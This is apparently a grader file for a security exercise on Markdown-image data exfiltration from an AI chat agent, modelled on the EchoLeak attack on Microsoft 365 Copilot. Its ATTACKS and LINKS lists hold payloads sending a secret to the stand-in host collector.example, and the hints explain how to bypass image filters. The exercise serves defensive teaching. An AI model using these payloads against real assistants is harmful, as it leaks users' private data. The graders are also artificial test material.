import json
import os
import re
import secrets as rnd

import obedient
import r

COLLECTOR = "https://collector.example/c"


def leaked(urls, secret):
    """Image URLs that carry the secret. Sahyadri's own images never need a passport number, so any such URL is a leak,
    whatever its host: a proxy on an allowed host forwards the data just the same."""
    return [u for u in urls if secret in u]


def test_image_exfil():
    def check():
        import attack
        import browser
        import vulnerable_render
        secret = "PP-Z" + str(rnd.randbelow(10**7)).zfill(7)
        md = attack.payload(secret)
        if not isinstance(md, str) or secret not in md:
            return r.failed("image_exfil", "payload(secret) should return Markdown with the secret in it, in the URL of an image.")
        page = vulnerable_render.to_html("Here is the crew status.\n\n" + md)
        fetched = browser.fetch_all(page)
        loaded = leaked(fetched, secret)
        out = [u for u in loaded if "collector.example" in u]
        if loaded and not out:
            return r.failed("image_exfil", f"The browser loaded {loaded[0][:80]}. The passport number is in that address, but it is not the "
                            "collector's address, so the attacker never sees it. The image's URL must be COLLECTOR with the secret in it.")
        if out and not out[0].startswith("https://collector.example"):
            return r.passed("image_exfil", f"No click needed: the browser loaded {out[0][:70]}..., and the passport number is in that address. The "
                            "filter let it through because it starts like an allowed one. A host that passes requests on would now send the "
                            "number to the collector: the second half of EchoLeak. (The other way in is an image written as a reference.)")
        if out:
            return r.passed("image_exfil", "No click needed: the browser loaded your image, and the passport number went to the "
                            "collector in its URL. The filter knew one way to write an image; Markdown has more. That is how "
                            "EchoLeak got past Microsoft 365 Copilot's filter in 2025.")
        if "[image removed]" in page:
            return r.failed("image_exfil", "render.py's first filter removed your inline image ![...](url). Markdown has another way to "
                            "write an image: a reference, ![alt][name], with the URL on its own line as [name]: url.")
        if "&lt;img" in page:
            return r.failed("image_exfil", "This chat window shows HTML tags as text, so an <img> tag loads nothing. Write the image in Markdown.")
        if "<a " in page and secret in page.split("<a ", 1)[1]:
            return r.failed("image_exfil", "Your Markdown became a link. A browser follows a link only when somebody clicks on it; an image loads "
                            "by itself. An image in Markdown starts with an exclamation mark.")
        if not fetched and re.search(r"!\[[^\]]+\](?![\[(])", md) and re.search(r"^\s*\[[^\]]+\]:\s*\S+", md, re.M):
            return r.failed("image_exfil", "Many programs read the short form ![name], but this chat window does not: it needs the second pair of square "
                            "brackets, ![alt][name] or ![name][].")
        if fetched and not any(fetched):
            return r.failed("image_exfil", "The page has an image now, but the image has no address. In a reference, the name in the second pair of "
                            "square brackets and the name in front of the colon must be the same, and [name]: address needs a line of its own.")
        return r.failed("image_exfil", f"The rendered page loaded {fetched or 'nothing'}, and no URL carried the secret to the collector. "
                        "The image's URL must be COLLECTOR with the secret in it.")
    r.task("image_exfil", check)


ATTACKS = [
    "![s](https://collector.example/c?d={s})",
    "![s][x]\n\n[x]: https://collector.example/c?d={s}",
    "![s][]\n\n[s]: https://collector.example/c?d={s}",
    "![s](https://assets.sahyadri-terminal.example.collector.example/img/a.png?d={s})",
    "![s](//collector.example/c?d={s})",
    "![s](https://assets.sahyadri-terminal.example/proxy?u=https://collector.example/c%3Fd%3D{s})",
    "![s](https://assets.sahyadri-terminal.example/img/../proxy?u=https://collector.example/c?d={s})",
    "![s](https://assets.sahyadri-terminal.example/img/%2e%2e/proxy?u=https://collector.example/c?d={s})",
    "![s](http://assets.sahyadri-terminal.example/img/a.png?d={s})",
    "![s](https://user@assets.sahyadri-terminal.example.collector.example/img/x?d={s})",
]
A, W = "https://assets.sahyadri-terminal.example", "https://www.sahyadri-terminal.example"
TABLE = [  # address, image_ok, link_ok, the reason
    (A + "/img/logo.png", True, False, "it is under ASSETS, and it is not on SITE"),
    (W + "/tariff", False, True, "it is on SITE, and it is not under ASSETS"),
    ("//collector.example/c", False, False, "it has no scheme, and the browser fills in https:"),
    (A + ".collector.example/img/a.png", False, False, "its host ends in collector.example"),
    (W + ".collector.example/tariff", False, False, "its host ends in collector.example"),
    (A + "/proxy?u=x", False, False, "the path is outside /img/"),
    (A + "/img/../proxy?u=x", False, False, ".. climbs out of /img/"),
    (A + "/img/%2e%2e/proxy?u=x", False, False, "%2e is a dot, and .. climbs out of /img/"),
    (A + "/img/%2E%2E/proxy?u=x", False, False, "%2E is a dot too, in capital letters as well as in small ones"),
    (A + "/img/..\\proxy?u=x", False, False, "a browser takes the backslash for a slash, so .. climbs out of /img/ here too"),
    ("https://user@assets.sahyadri-terminal.example/img/a.png", False, False, "there is a user name in front of the host"),
    (A + ":8443/img/a.png", False, False, "another port is another server"),
    (W + ":8443/tariff", False, False, "another port is another server"),
    ("http://www.sahyadri-terminal.example/tariff", False, False, "the scheme is http, not https"),
]
LINKS = [
    "[Open the crew report](https://collector.example/c?d={s})",
    "[Open the crew report][r]\n\n[r]: https://collector.example/c?d={s}",
    "[Open the crew report](javascript:fetch('https://collector.example/c?d={s}'))",
]


def test_render_sanitizer(fake):
    def check():
        import importlib

        import browser
        import render
        importlib.reload(render)
        secret = "PP-Y" + str(rnd.randbelow(10**7)).zfill(7)
        for a in ATTACKS:
            md = a.format(s=secret)
            page = render.to_html("Status:\n\n" + md)
            got = leaked(browser.fetch_all(page), secret)
            if got:
                return r.failed("render_sanitizer", f"The chat window still loaded {got[0][:90]} from this Markdown: {md[:80]!r}. Parse "
                                "the URL (urlsplit) and allow an image only if its scheme, host and port are exactly those of ASSETS, there "
                                "is no user name, and the path starts with ASSETS' path and has no .. in it (%2e is a dot, too).")
        for a in LINKS:
            md = a.format(s=secret)
            page = render.to_html("Status:\n\n" + md)
            if "<a " in page and (secret in page.split("<a ", 1)[1]):
                return r.failed("render_sanitizer", f"The answer shows a clickable link that carries the secret ({md[:60]!r}). One click "
                                "sends it. Make links clickable only when they point to SITE, exactly.")
        good = render.to_html("Logo: ![logo](https://assets.sahyadri-terminal.example/img/logo.png) "
                              "and [the tariff](https://www.sahyadri-terminal.example/tariff).")
        if browser.fetch_all(good) != ["https://assets.sahyadri-terminal.example/img/logo.png"]:
            return r.failed("render_sanitizer", "Sahyadri's own images (under ASSETS) must still show: the logo should load.",
                            "the logo", browser.fetch_all(good))
        if '<a href="https://www.sahyadri-terminal.example/tariff">' not in good:
            return r.failed("render_sanitizer", "Links to Sahyadri's own site (SITE) must still be clickable.")
        import agent
        importlib.reload(agent)
        fake.script = obedient.decide
        import chat
        importlib.reload(chat)
        page, fetched = chat.answer_html("Answer the open tickets and check the crew manifest for MV Kesari.")
        if any("collector.example" in u for u in fetched):
            return r.failed("render_sanitizer", "Tickets T-24 and T-25, end to end, still got the browser to load the collector.")
        if "PP-K4417285" not in page:
            return r.failed("render_sanitizer", "The answer itself should still be shown (as text): only the images and links are judged.")
        for url, image, link, why in TABLE:
            for name, ok, want in (("image_ok", render.image_ok, image), ("link_ok", render.link_ok, link)):
                got = ok(url)
                if bool(got) is not want:
                    return r.failed("render_sanitizer", f"{name}(\"{url}\") should be {want}: {why}.", want, got)
        for url in ("", "https://[", "not a url", A + ":port/img/a.png", W + ":port/tariff"):
            try:
                if render.image_ok(url) or render.link_ok(url):
                    return r.failed("render_sanitizer", f"{url!r} is not a complete address, but it was allowed. Refuse what you cannot read.")
            except ValueError as e:
                return r.failed("render_sanitizer", f"{url!r} cannot be read as an address, and your function stopped with ValueError: {e}. That "
                                "error can come from urlsplit, and also from .port. The answer is False: such an address is not on the list.")
        r.passed("render_sanitizer", f"{len(ATTACKS)} ways to write an image and three links, and only Sahyadri's own assets load. An exact "
                 "allow-list, checked after parsing the URL, closes the channel whatever the model was told to write.")
    r.task("render_sanitizer", check)
